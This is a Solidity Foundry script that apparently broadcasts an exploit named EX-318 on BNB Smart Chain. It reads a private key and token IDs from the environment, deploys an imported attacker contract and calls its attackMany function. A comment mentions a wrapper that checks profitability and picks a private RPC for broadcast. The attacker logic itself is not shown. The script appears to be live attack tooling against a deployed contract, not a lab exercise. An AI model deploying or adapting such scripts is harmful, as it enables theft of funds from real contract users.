// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {EX318Attacker} from "../src/EX318Attacker.sol";

interface Vm {
    function startBroadcast(uint256 privateKey) external;
    function stopBroadcast() external;
    function envUint(string calldata name) external returns (uint256);
    function envOr(string calldata name, string calldata defaultValue) external returns (string memory);
    function addr(uint256 privateKey) external returns (address);
}

/// @notice Broadcast script for EX-318. Reads PRIVATE_KEY only from env.
///         Run without --broadcast for simulation, or through run.sh which gates
///         the NO-GO economics and selects a private BSC RPC for broadcast.
contract EX318Attack {
    Vm constant vm = Vm(address(uint160(uint256(keccak256("hevm cheat code")))));

    function parseIds(string memory s) internal pure returns (uint256[] memory) {
        bytes memory b = bytes(s);
        uint256 count;
        for (uint256 i = 0; i < b.length; i++) {
            if (b[i] == ",") count++;
        }
        uint256[] memory tmp = new uint256[](b.length == 0 ? 0 : count + 1);
        uint256 n;
        uint256 cur;
        bool have;
        for (uint256 i = 0; i < b.length; i++) {
            bytes1 c = b[i];
            if (c >= "0" && c <= "9") {
                cur = cur * 10 + (uint8(c) - 48);
                have = true;
            } else if (c == ",") {
                if (have) {
                    tmp[n++] = cur;
                    cur = 0;
                    have = false;
                }
            } else if (c == " " || c == "\t" || c == "\n" || c == "\r") {
                // skip whitespace
            } else {
                revert("bad TOKEN_IDS");
            }
        }
        if (have) tmp[n++] = cur;
        uint256[] memory ids = new uint256[](n);
        for (uint256 i = 0; i < n; i++) ids[i] = tmp[i];
        return ids;
    }

    function run() external {
        uint256 pk = vm.envUint("PRIVATE_KEY");
        address owner = vm.addr(pk);
        string memory idStr = vm.envOr("TOKEN_IDS", string("8,10"));
        uint256[] memory ids = parseIds(idStr);
        require(ids.length > 0, "empty TOKEN_IDS");

        vm.startBroadcast(pk);
        EX318Attacker attacker = new EX318Attacker(owner);
        attacker.attackMany{value: ids.length}(ids);
        vm.stopBroadcast();
    }
}
